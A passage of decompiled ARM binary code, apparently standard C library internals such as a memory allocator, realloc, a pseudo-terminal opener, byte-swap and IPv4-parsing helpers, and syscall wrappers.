    iVar16 = iVar25 * iVar19 + *(int *)(iVar27 + 8);
    uVar11 = (iVar25 - ((uint)uVar3 * 0x10 + -4)) - 4;
    puVar17 = (undefined4 *)(iVar16 + 0x10);
    if (*(char *)(iVar16 + 0xd) != '\0') {
      uVar26 = *(ushort *)(iVar16 + 0xe) + 1;
    }
    uVar22 = uVar11 >> 4;
    uVar26 = uVar26 & 0xff;
    if (*(char *)(iVar16 + 0xc) != '\0') {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5c28c);
      (*pcVar1)();
    }
    if (uVar22 < uVar26) {
      uVar11 = uVar22 | uVar11 >> 5;
      uVar11 = uVar11 | uVar11 >> 2;
      uVar26 = uVar26 & (uVar11 | uVar11 >> 4);
      if (uVar22 < uVar26) {
        uVar26 = uVar26 + ~uVar22;
      }
      if (uVar22 < uVar26) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5c2bc);
        (*pcVar1)();
      }
    }
    puVar21 = puVar17;
    if (uVar26 != 0) {
      *(undefined1 *)(iVar16 + 0xd) = 0xe0;
      puVar21 = puVar17 + uVar26 * 4;
      *(short *)(iVar16 + 0xe) = (short)uVar26;
      *(undefined1 *)(puVar21 + -1) = 0;
    }
    iVar27 = *(int *)(iVar27 + 8);
    *(char *)((int)puVar21 + -3) = (char)iVar19;
    *(short *)((int)puVar21 + -2) = (short)((uint)((int)puVar21 + (-0x10 - iVar27)) >> 4);
    iVar27 = (int)puVar17 + ((iVar25 + -4) - (int)(puVar21 + (uint)uVar3 * 4)) + 4;
    iVar19 = 0;
    if ((iVar27 != 0) &&
       (*(undefined1 *)((int)puVar17 + ((iVar25 + -4) - iVar27)) = 0, iVar19 = iVar27, 4 < iVar27))
    {
      *(undefined1 *)((int)puVar17 + iVar25 + -9) = 0;
      *(int *)((int)puVar17 + iVar25 + -8) = iVar27;
      iVar19 = 5;
    }
    *(byte *)((int)puVar21 + -3) = *(byte *)((int)puVar21 + -3) & 0x1f | (byte)(iVar19 << 5);
    piVar8[5] = piVar8[5] & 0xfff;
    *(byte *)((int)puVar21 + -3) = *(byte *)((int)puVar21 + -3) & 0x1f | 0xc0;
    uVar11 = 0xffffffff;
    iVar19 = 0xc;
    do {
      *(undefined1 *)((int)puVar21 + iVar19) = 0;
      uVar11 = uVar11 + 1;
      iVar19 = iVar19 + iVar13;
    } while (uVar24 != uVar11);
    goto LAB_0005c38c;
  }
  bVar30 = false;
  if (param_1 - 7 < 0x20) {
    pbVar15 = (byte *)((int)&DAT_000867a0 + param_1 + 1);
    bVar10 = *pbVar15;
    bVar30 = 99 < bVar10;
    if ((byte)(&DAT_00086781)[param_1] == 0) goto LAB_0005c0dc;
    if ((int)((uint)DAT_000867c8 - (uint)(byte)(&DAT_00086781)[param_1]) < 10) {
      bVar7 = 0x96;
      if (bVar10 < 99) {
        bVar7 = bVar10 + 1;
      }
      *pbVar15 = bVar7;
      goto LAB_0005c0dc;
    }
    if (DAT_000867c8 != 0xff) goto LAB_0005c474;
LAB_0005c0e8:
    DAT_00086788 = 0;
    DAT_00086790 = 0;
    DAT_00086798 = 0;
    DAT_000867a0 = 0;
    DAT_000867c8 = 1;
  }
  else {
LAB_0005c0dc:
    if (DAT_000867c8 == 0xff) goto LAB_0005c0e8;
LAB_0005c474:
    DAT_000867c8 = DAT_000867c8 + 1;
  }
  if (((int)param_1 < 0x20) && ((param_1 & 1) == 0)) {
    uVar22 = *(int *)(&DAT_000866cc + iVar19) + uVar22;
  }
  if ((uVar22 < uVar24 << 2) && (!bVar30)) {
    uVar18 = param_1 & 3;
    if (((uVar18 != 1) || (uVar14 = 2, uVar26 < uVar11 * 8 || uVar26 + uVar11 * -8 == 0)) &&
       ((uVar18 != 2 || (uVar14 = 3, uVar26 < uVar11 * 4 || uVar26 + uVar11 * -4 == 0)))) {
      bVar31 = uVar26 < uVar11 * 8;
      bVar28 = uVar26 + uVar11 * -8 == 0;
      bVar6 = uVar18 != 0;
      bVar29 = bVar6 || (bVar31 || bVar28);
      uVar14 = uVar24;
      if (!bVar6 && (!bVar31 && !bVar28)) {
        uVar14 = 3;
      }
      if (bVar6 || (bVar31 || bVar28)) {
        bVar29 = uVar18 == 0;
      }
      if ((bVar29) && (uVar14 = uVar24, uVar11 * 2 <= uVar26 && uVar26 + uVar11 * -2 != 0)) {
        uVar14 = 5;
      }
    }
  }
  uVar24 = uVar14 * iVar13 + (-(uVar14 * iVar13) - 0x10 & uVar11 - 1) + 0x10;
  if ((!bVar30) && (uVar14 < 8)) {
    uVar26 = param_2 + (uVar11 - 1 & -param_2 - 0x14U) + 0x14;
    if (iVar13 + 0x10U <= uVar26) {
      uVar18 = uVar11 * 4;
      bVar30 = uVar26 == uVar18;
      if (uVar18 <= uVar26) {
        uVar11 = uVar14 << 1;
        bVar30 = uVar11 == uVar22;
      }
      if ((uVar18 > uVar26 || uVar11 < uVar22) || bVar30) goto joined_r0x0005c568;
    }
    uVar14 = 1;
    uVar24 = uVar26;
  }
joined_r0x0005c568:
  if (0x7ffffffe < uVar24) {
    iVar19 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(undefined4 *)(iVar19 + -0x5c) = 0xc;
    *piVar8 = 0;
    piVar8[1] = 0;
    piVar8[4] = 0;
    piVar8[5] = 0;
    piVar8[4] = 0;
    piVar8[5] = 0;
    if (piVar8[1] != 0) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5c60c);
      (*pcVar1)();
    }
    if (*piVar8 != 0) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5c61c);
      (*pcVar1)();
    }
    if (DAT_000865e8 == (int *)0x0) {
      piVar8[1] = (int)piVar8;
LAB_0005c654:
      *piVar8 = (int)piVar8;
      DAT_000865e8 = piVar8;
      return -1;
    }
LAB_0005c62c:
    iVar19 = *DAT_000865e8;
    piVar8[1] = (int)DAT_000865e8;
    *(int **)(iVar19 + 4) = piVar8;
    *piVar8 = iVar19;
    *(int **)piVar8[1] = piVar8;
    return -1;
  }
  software_interrupt(0);
  puVar21 = (undefined4 *)0x0;
  DAT_000865e4 = DAT_000865e4 + 1;
  piVar8[5] = piVar8[5] & 0xfffU | uVar24 & 0x7ffff000;
  uVar24 = (uint)(0xff0 / ((ulonglong)uVar3 << 4));
  if (uVar14 <= uVar24) {
    uVar24 = uVar14;
  }
  if (uVar24 < 2) {
    uVar24 = 1;
  }
LAB_0005c38c:
  *puVar9 = *puVar9 + uVar14;
  piVar8[3] = (2 << (uVar24 - 1 & 0xff)) + -1;
  uVar11 = piVar8[3];
  piVar8[2] = (int)puVar21;
  *puVar21 = piVar8;
  piVar8[4] = ~uVar11 + (2 << (uVar14 - 1 & 0xff));
  *(byte *)(piVar8[2] + 4) = *(byte *)(piVar8[2] + 4) & 0xe0 | (byte)(uVar24 - 1) & 0x1f;
  piVar8[3] = piVar8[3] + -1;
  piVar8[5] = uVar14 - 1 & 0x1f | (param_1 & 0x3f) << 6 | piVar8[5] & 0xfffff000U | 0x20;
  if (piVar8[1] != 0) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c414);
    (*pcVar1)();
  }
  if (*piVar8 == 0) {
    puVar17 = (undefined4 *)*puVar23;
    if (puVar17 == (undefined4 *)0x0) {
      piVar8[1] = (int)piVar8;
      piVar12 = piVar8;
    }
    else {
      piVar12 = (int *)*puVar17;
      piVar8[1] = (int)puVar17;
      piVar12[1] = (int)piVar8;
      puVar23 = (undefined4 *)piVar8[1];
    }
    *piVar8 = (int)piVar12;
    *puVar23 = piVar8;
    return 0;
  }
                    /* WARNING: Does not return */
  pcVar1 = (code *)software_udf(0,0x5c428);
  (*pcVar1)();
}


// ---------------------------------------------------------
// Function: FUN_0005c750 @ 0005c750
// ---------------------------------------------------------

uint FUN_0005c750(uint param_1,char *param_2)

{
  code *pcVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  char *pcVar6;
  uint uVar7;
  char *pcVar8;
  uint uVar9;
  char *pcVar10;
  uint *puVar11;
  uint uVar12;
  int iVar13;
  bool bVar14;
  
  if (param_1 == 0) {
    uVar5 = FUN_0005b8cc(param_2);
    return uVar5;
  }
  if ((char *)0x7fffeffe < param_2) {
    iVar3 = coproc_movefrom_User_R_Thread_and_Process_ID();
    *(undefined4 *)(iVar3 + -0x5c) = 0xc;
    return 0;
  }
  if ((param_1 & 0xf) != 0) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c790);
    (*pcVar1)();
  }
  uVar5 = (uint)*(ushort *)(param_1 - 2);
  if (*(char *)(param_1 - 4) != '\0') {
    if (uVar5 != 0) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5c7b0);
      (*pcVar1)();
    }
    uVar5 = *(uint *)(param_1 - 8);
    if ((int)uVar5 < 0x10000) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5c7c0);
      (*pcVar1)();
    }
  }
  uVar7 = *(byte *)(param_1 - 3) & 0x1f;
  puVar11 = (uint *)(param_1 + uVar5 * -0x10 + -0x10);
  uVar12 = *puVar11;
  if (*(uint **)(uVar12 + 8) != puVar11) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c7dc);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar12 + 0x14) & 0x1f) < uVar7) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c7f0);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar12 + 0xc) & 1 << uVar7) != 0) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c808);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar12 + 0x10) & 1 << uVar7) != 0) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c818);
    (*pcVar1)();
  }
  if (*(int *)(uVar12 & 0xfffff000) != DAT_000865d8 ||
      ((int *)(uVar12 & 0xfffff000))[1] != DAT_000865dc) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c844);
    (*pcVar1)();
  }
  uVar9 = (uint)(*(int *)(uVar12 + 0x14) << 0x14) >> 0x1a;
  if (uVar9 < 0x30) {
    if ((int)uVar5 < (int)(*(ushort *)(&DAT_000260c0 + uVar9 * 2) * uVar7)) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5c874);
      (*pcVar1)();
    }
    if ((int)((uVar7 + 1) * (uint)*(ushort *)(&DAT_000260c0 + uVar9 * 2)) <= (int)uVar5) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5c898);
      (*pcVar1)();
    }
  }
  else if (uVar9 != 0x3f) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c8a8);
    (*pcVar1)();
  }
  uVar7 = *(uint *)(uVar12 + 0x14);
  if ((0xfff < uVar7) && ((uVar7 >> 4 & 0xffffff00) - 1 < uVar5)) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c8cc);
    (*pcVar1)();
  }
  bVar2 = *(byte *)(param_1 - 3);
  if ((uVar7 < 0x1000) || ((uVar7 & 0x1f) != 0)) {
    iVar3 = (uint)*(ushort *)(&DAT_000260c0 + ((uVar7 << 0x14) >> 0x1a) * 2) << 4;
  }
  else {
    iVar3 = (uVar7 & 0xfffff000) - 0x10;
  }
  pcVar10 = (char *)(uint)(bVar2 >> 5);
  iVar13 = iVar3 * (bVar2 & 0x1f) + *(int *)(uVar12 + 8) + 0x10;
  pcVar6 = (char *)(iVar13 + iVar3);
  pcVar8 = pcVar6 + -4;
  if (0x9f < bVar2) {
    if (pcVar10 != (char *)0x5) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5ca20);
      (*pcVar1)();
    }
    pcVar10 = *(char **)(pcVar6 + -8);
    if (pcVar10 < (char *)0x5) {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5ca30);
      (*pcVar1)();
    }
    if (pcVar6[-9] != '\0') {
                    /* WARNING: Does not return */
      pcVar1 = (code *)software_udf(0,0x5c950);
      (*pcVar1)();
    }
  }
  if (pcVar8 + -param_1 < pcVar10) {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c960);
    (*pcVar1)();
  }
  pcVar10 = pcVar8 + -(int)pcVar10;
  if (*pcVar10 != '\0') {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c974);
    (*pcVar1)();
  }
  if (*pcVar8 != '\0') {
                    /* WARNING: Does not return */
    pcVar1 = (code *)software_udf(0,0x5c984);
    (*pcVar1)();
  }
  if (("" < param_2) || (pcVar8 + -param_1 < param_2)) {
    pcVar8 = *(char **)(uVar12 + 0x14);
    pcVar6 = (char *)((uint)((int)pcVar8 << 0x14) >> 0x1a);
    if (("" < param_2) && ((char *)0x2f < pcVar6)) {
      if (pcVar6 != (char *)0x3f) {
                    /* WARNING: Does not return */
        pcVar1 = (code *)software_udf(0,0x5c9dc);
        (*pcVar1)();
      }
      iVar13 = param_1 - iVar13;
      uVar5 = *(uint *)(uVar12 + 8);
      pcVar8 = (char *)((uint)pcVar8 & 0xfffff000);
      pcVar6 = (char *)((uint)(param_2 + iVar13 + 0x1013) & 0xfffff000);
      if (pcVar8 != pcVar6) {
        if ((char *)0x7ffffffe < pcVar6) {
          pcVar6 = (char *)0xc;
          pcVar8 = (char *)coproc_movefrom_User_R_Thread_and_Process_ID();
          pcVar8[-0xffffffff0000005c] = '\f';
          pcVar8[-0xffffffff0000005b] = '\0';
          pcVar8[-0xffffffff0000005a] = '\0';
          pcVar8[-0xffffffff00000059] = '\0';
          goto LAB_0005cb78;
        }
        pcVar8 = (char *)0x1;
        software_interrupt(0);
        if (0xfffff000 < uVar5) {
          iVar3 = -uVar5;
          uVar5 = 0xffffffff;
          iVar4 = coproc_movefrom_User_R_Thread_and_Process_ID();
          *(int *)(iVar4 + -0x5c) = iVar3;
        }
      }
      if (uVar5 != 0xffffffff) {
        *(uint *)(uVar12 + 8) = uVar5;
        *(uint *)(uVar12 + 0x14) = *(uint *)(uVar12 + 0x14) & 0xfff | (uint)pcVar6;
        uVar7 = uVar5 + 0x10 + iVar13;
        pcVar10 = pcVar6 + (uVar5 - 4);
        *pcVar10 = '\0';
        iVar13 = (int)pcVar10 - (int)(param_2 + uVar7);
        iVar3 = 0;
        if ((iVar13 != 0) && (pcVar10[-iVar13] = '\0', iVar3 = iVar13, 4 < iVar13)) {
          pcVar6[uVar5 - 9] = '\0';
          *(int *)(pcVar6 + (uVar5 - 8)) = iVar13;
          iVar3 = 5;
        }
        *(byte *)(uVar7 - 3) = *(byte *)(uVar7 - 3) & 0x1f | (byte)(iVar3 << 5);
        return uVar7;
      }
    }
  }
  else {
    uVar5 = (uint)(param_2 + 3) >> 4;
    if ((char *)0x9c < param_2) {
      iVar3 = 0x7a;
      if (uVar5 < *(ushort *)(&DAT_000260c0 + (LZCOUNT(uVar5 + 1) * -4 + 0x79) * 2)) {
        iVar3 = 0x78;
      }
      uVar7 = iVar3 + LZCOUNT(uVar5 + 1) * -4;
      bVar14 = *(ushort *)(&DAT_000260c0 + uVar7 * 2) <= uVar5;
      uVar5 = uVar7;
      if (bVar14) {
        uVar5 = uVar7 | 1;
      }
    }
    if ((int)((uint)(*(int *)(uVar12 + 0x14) << 0x14) >> 0x1a) <= (int)(uVar5 + 1)) {
      iVar3 = (int)pcVar8 - (int)(param_2 + param_1);
      if (iVar3 == 0) {
        iVar3 = 0;
      }
      else {
        pcVar8[-iVar3] = '\0';
        if (4 < iVar3) {
          *(int *)(pcVar6 + -8) = iVar3;
          iVar3 = 5;
          pcVar6[-9] = '\0';
        }
      }
      *(byte *)(param_1 - 3) = *(byte *)(param_1 - 3) & 0x1f | (byte)(iVar3 << 5);
      return param_1;
    }
  }
LAB_0005cb78:
  uVar5 = FUN_0005b8cc(param_2,param_2,pcVar6,pcVar8);
  if (uVar5 != 0) {
    if (pcVar10 + -param_1 < param_2) {
      param_2 = pcVar10 + -param_1;
    }
    FUN_00036ed0(uVar5,param_1,param_2);
    FUN_0005ae1c(param_1);
    return uVar5;
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_0005cbdc @ 0005cbdc
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005cc94) */

uint FUN_0005cbdc(uint param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int *piVar1;
  int iVar2;
  undefined1 auStack_130 [260];
  uint local_2c;
  undefined4 local_8;
  undefined4 local_4;
  
  local_2c = (uint)&local_8 | 4;
  software_interrupt(0);
  if (param_1 == 0xffffffe7) {
    iVar2 = 0;
    piVar1 = &DAT_00026120;
    do {
      if (*piVar1 == param_2) {
        local_8 = param_3;
        local_4 = param_4;
        FUN_0005ccd4(piVar1,auStack_130,param_3,1);
        software_interrupt(0);
        goto LAB_0005cca8;
      }
      iVar2 = iVar2 + 1;
      piVar1 = piVar1 + 5;
    } while (iVar2 != 0x14);
    param_1 = 0xffffffe7;
  }
  else {
LAB_0005cca8:
    if (param_1 < 0xfffff001) {
      return param_1;
    }
  }
  iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar2 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005ccd4 @ 0005ccd4
// ---------------------------------------------------------

void FUN_0005ccd4(int param_1,int param_2,int param_3,uint param_4)

{
  byte bVar1;
  int iVar2;
  int *piVar3;
  undefined4 uVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  int local_34;
  int local_30;
  int local_2c;
  
  bVar1 = *(byte *)(param_1 + 9);
  while( true ) {
    if ((bVar1 & param_4) == 0) {
      return;
    }
    bVar1 = *(byte *)(param_1 + 8);
    if (bVar1 != 0) break;
    FUN_0005ccd4(param_1 + 0x14,param_2,param_3,param_4);
    FUN_0005ccd4(param_1 + 0x28,param_2 + 4,param_3 + 8,param_4);
    FUN_0005ccd4(param_1 + 0x3c,param_2 + 0x44,param_3 + 0x48,param_4);
    bVar1 = *(byte *)(param_1 + 0x45);
    param_3 = param_3 + 0x4c;
    param_2 = param_2 + 0x48;
    param_1 = param_1 + 0x3c;
  }
  if (*(char *)(param_1 + 0xb) == '\0') {
    iVar5 = 0;
    iVar8 = 0;
  }
  else {
    iVar8 = 0;
    iVar5 = 0;
    uVar6 = 0;
    do {
      uVar7 = (uint)*(byte *)(param_1 + uVar6 + 0xc);
      iVar2 = (uVar7 - iVar5) + iVar8;
      iVar2 = (-iVar2 & 7U) + iVar2;
      if (param_4 == 1) {
        FUN_00036ed0(param_2 + iVar5,param_3 + iVar8);
        FUN_00036ed0(&local_30,param_3 + iVar2,8);
        piVar3 = &local_34;
        iVar5 = param_2 + uVar7;
        uVar4 = 4;
      }
      else {
        FUN_00036ed0(param_3 + iVar8,param_2 + iVar5);
        FUN_00036ed0(&local_34,param_2 + uVar7,4);
        piVar3 = &local_30;
        local_30 = local_34;
        uVar4 = 8;
        local_2c = local_34 >> 0x1f;
        iVar5 = param_3 + iVar2;
      }
      local_34 = local_30;
      FUN_00036ed0(iVar5,piVar3,uVar4);
      uVar6 = uVar6 + 1;
      iVar5 = uVar7 + 4;
      iVar8 = iVar2 + 8;
    } while (uVar6 < *(byte *)(param_1 + 0xb));
  }
  if (param_4 == 1) {
    iVar2 = param_2 + iVar5;
    param_3 = param_3 + iVar8;
  }
  else {
    iVar2 = param_3 + iVar8;
    param_3 = param_2 + iVar5;
  }
  FUN_00036ed0(iVar2,param_3,(uint)bVar1 - iVar5);
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005ce5c @ 0005ce5c
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0005cea8) */
/* WARNING: Removing unreachable block (ram,0x0005cf70) */
/* WARNING: Removing unreachable block (ram,0x0005cfc4) */
/* WARNING: Removing unreachable block (ram,0x0005cfcc) */

ulonglong FUN_0005ce5c(undefined4 *param_1,uint *param_2)

{
  byte bVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  undefined1 auStack_3c [20];
  undefined4 local_28;
  
  local_28 = 0;
  software_interrupt(0);
  iVar4 = coproc_movefrom_User_R_Thread_and_Process_ID();
  bVar1 = *(byte *)(iVar4 + -0x50);
  *(undefined1 *)(iVar4 + -0x50) = 1;
  iVar2 = FUN_0005cbdc("/dev/ptmx",0x40045431,&local_28,0);
  if ((iVar2 == 0) && (iVar2 = FUN_0005cbdc("/dev/ptmx",0x80045430,&local_28), iVar2 == 0)) {
    FUN_0005e098(auStack_3c,0x14,"/dev/pts/%d",local_28);
    software_interrupt(0);
    if (auStack_3c < (undefined1 *)0xfffff001) {
      if (-1 < (int)auStack_3c) {
        *param_1 = "/dev/ptmx";
        *param_2 = (uint)auStack_3c;
        uVar3 = 0;
        goto LAB_0005cfd0;
      }
    }
    else {
      *(int *)(iVar4 + -0x5c) = -(int)auStack_3c;
    }
  }
  software_interrupt(0);
  uVar3 = 0xffffffff;
LAB_0005cfd0:
  if (bVar1 < 3) {
    *(byte *)(iVar4 + -0x50) = bVar1;
  }
  return (ulonglong)CONCAT14(bVar1,uVar3);
}


// ---------------------------------------------------------
// Function: FUN_0005cfe4 @ 0005cfe4
// ---------------------------------------------------------

uint FUN_0005cfe4(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005d00c @ 0005d00c
// ---------------------------------------------------------

uint FUN_0005d00c(uint param_1,uint param_2)

{
  undefined4 uVar1;
  int iVar2;
  uint in_stack_00000008;
  uint in_stack_0000000c;
  
  if ((in_stack_00000008 & 0xfff) == 0 && in_stack_0000000c >> 0xc == 0) {
    if (param_2 < 0x7fffffff) {
      software_interrupt(0);
      if (param_1 < 0xfffff001) {
        return param_1;
      }
      iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
      *(uint *)(iVar2 + -0x5c) = -param_1;
      return 0xffffffff;
    }
    uVar1 = 0xc;
    iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  }
  else {
    uVar1 = 0x16;
    iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  }
  *(undefined4 *)(iVar2 + -0x5c) = uVar1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005d0b8 @ 0005d0b8
// ---------------------------------------------------------

uint FUN_0005d0b8(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005d0ec @ 0005d0ec
// ---------------------------------------------------------

uint FUN_0005d0ec(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005d124 @ 0005d124
// ---------------------------------------------------------

void FUN_0005d124(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return;
}


// ---------------------------------------------------------
// Function: FUN_0005d154 @ 0005d154
// ---------------------------------------------------------

uint FUN_0005d154(uint param_1)

{
  uint uVar1;
  int iVar2;
  
  software_interrupt(0);
  uVar1 = 0xffffffa4;
  if ((param_1 != 0xffffffa4) && (uVar1 = param_1, param_1 < 0xfffff001)) {
    return param_1;
  }
  iVar2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar2 + -0x5c) = -uVar1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005d1a0 @ 0005d1a0
// ---------------------------------------------------------

uint FUN_0005d1a0(uint param_1)

{
  return param_1 << 0x18 | (param_1 >> 8 & 0xff) << 0x10 | (param_1 >> 0x10 & 0xff) << 8 |
         param_1 >> 0x18;
}


// ---------------------------------------------------------
// Function: FUN_0005d1a8 @ 0005d1a8
// ---------------------------------------------------------

uint FUN_0005d1a8(uint param_1)

{
  return (param_1 >> 0x10) << 0x18 | (param_1 >> 0x18) << 0x10 | (param_1 & 0xff) << 8 |
         param_1 >> 8 & 0xff;
}


// ---------------------------------------------------------
// Function: FUN_0005d1b0 @ 0005d1b0
// ---------------------------------------------------------

undefined4 FUN_0005d1b0(char *param_1,int param_2)

{
  byte *pbVar1;
  char cVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  
  iVar5 = 0;
  do {
    iVar4 = 0;
    iVar3 = 0;
    do {
      pbVar1 = (byte *)(param_1 + iVar3);
      if (9 < *pbVar1 - 0x30) {
        if (iVar3 != 1) {
          if (iVar3 == 0) {
            return 0;
          }
          goto LAB_0005d200;
        }
        iVar3 = 1;
        if (0xff < iVar4) {
          return 0;
        }
        goto LAB_0005d22c;
      }
      iVar3 = iVar3 + 1;
      iVar4 = (uint)*pbVar1 + iVar4 * 10 + -0x30;
    } while (iVar3 != 3);
    iVar3 = 3;
LAB_0005d200:
    if (*param_1 == '0') {
      return 0;
    }
    if (0xff < iVar4) {
      return 0;
    }
LAB_0005d22c:
    cVar2 = param_1[iVar3];
    *(char *)(param_2 + iVar5) = (char)iVar4;
    if (iVar5 == 3 && cVar2 == '\0') {
      return 1;
    }
    if (cVar2 != '.') {
      return 0;
    }
    iVar5 = iVar5 + 1;
    param_1 = param_1 + iVar3 + 1;
    if (iVar5 == 4) {
      return 0;
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0005d278 @ 0005d278
// ---------------------------------------------------------

uint FUN_0005d278(uint param_1)

{
  return param_1 << 0x18 | (param_1 >> 8 & 0xff) << 0x10 | (param_1 >> 0x10 & 0xff) << 8 |
         param_1 >> 0x18;
}


// ---------------------------------------------------------
// Function: FUN_0005d280 @ 0005d280
// ---------------------------------------------------------

uint FUN_0005d280(uint param_1)

{
  return (param_1 >> 0x10) << 0x18 | (param_1 >> 0x18) << 0x10 | (param_1 & 0xff) << 8 |
         param_1 >> 8 & 0xff;
}


// ---------------------------------------------------------
// Function: FUN_0005d288 @ 0005d288
// ---------------------------------------------------------

uint FUN_0005d288(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005d2b8 @ 0005d2b8
// ---------------------------------------------------------

uint FUN_0005d2b8(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005d2e8 @ 0005d2e8
// ---------------------------------------------------------

uint FUN_0005d2e8(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005d31c @ 0005d31c
// ---------------------------------------------------------

uint FUN_0005d31c(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
// Function: FUN_0005d34c @ 0005d34c
// ---------------------------------------------------------

undefined8 FUN_0005d34c(uint param_1,int param_2,int param_3,uint *param_4,uint param_5)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_2 == 1 && param_1 == 0xffffffa4) {
    if (param_3 - 0x3fU < 2) {
      param_2 = 1;
      software_interrupt(0);
      goto LAB_0005d374;
    }
    if (1 < param_3 - 0x42U) {
      param_1 = 0xffffffa4;
      goto LAB_0005d37c;
    }
    if (param_5 < 0x10) {
      iVar1 = 0x16;
      param_2 = coproc_movefrom_User_R_Thread_and_Process_ID();
    }
    else {
      if (param_4[1] + (uint)(0x7fffffff < *param_4) == 0) {
        param_2 = 1;
        software_interrupt(0);
        goto LAB_0005d374;
      }
      iVar1 = 0x5f;
      param_2 = coproc_movefrom_User_R_Thread_and_Process_ID();
    }
  }
  else {
LAB_0005d374:
    if (param_1 < 0xfffff001) goto LAB_0005d38c;
LAB_0005d37c:
    iVar1 = -param_1;
    param_2 = coproc_movefrom_User_R_Thread_and_Process_ID();
  }
  *(int *)(param_2 + -0x5c) = iVar1;
  param_1 = 0xffffffff;
LAB_0005d38c:
  return CONCAT44(param_2,param_1);
}


// ---------------------------------------------------------
// Function: FUN_0005d44c @ 0005d44c
// ---------------------------------------------------------

uint FUN_0005d44c(uint param_1)

{
  int iVar1;
  
  software_interrupt(0);
  if (param_1 < 0xfffff001) {
    return param_1;
  }
  iVar1 = coproc_movefrom_User_R_Thread_and_Process_ID();
  *(uint *)(iVar1 + -0x5c) = -param_1;
  return 0xffffffff;
}


// ---------------------------------------------------------
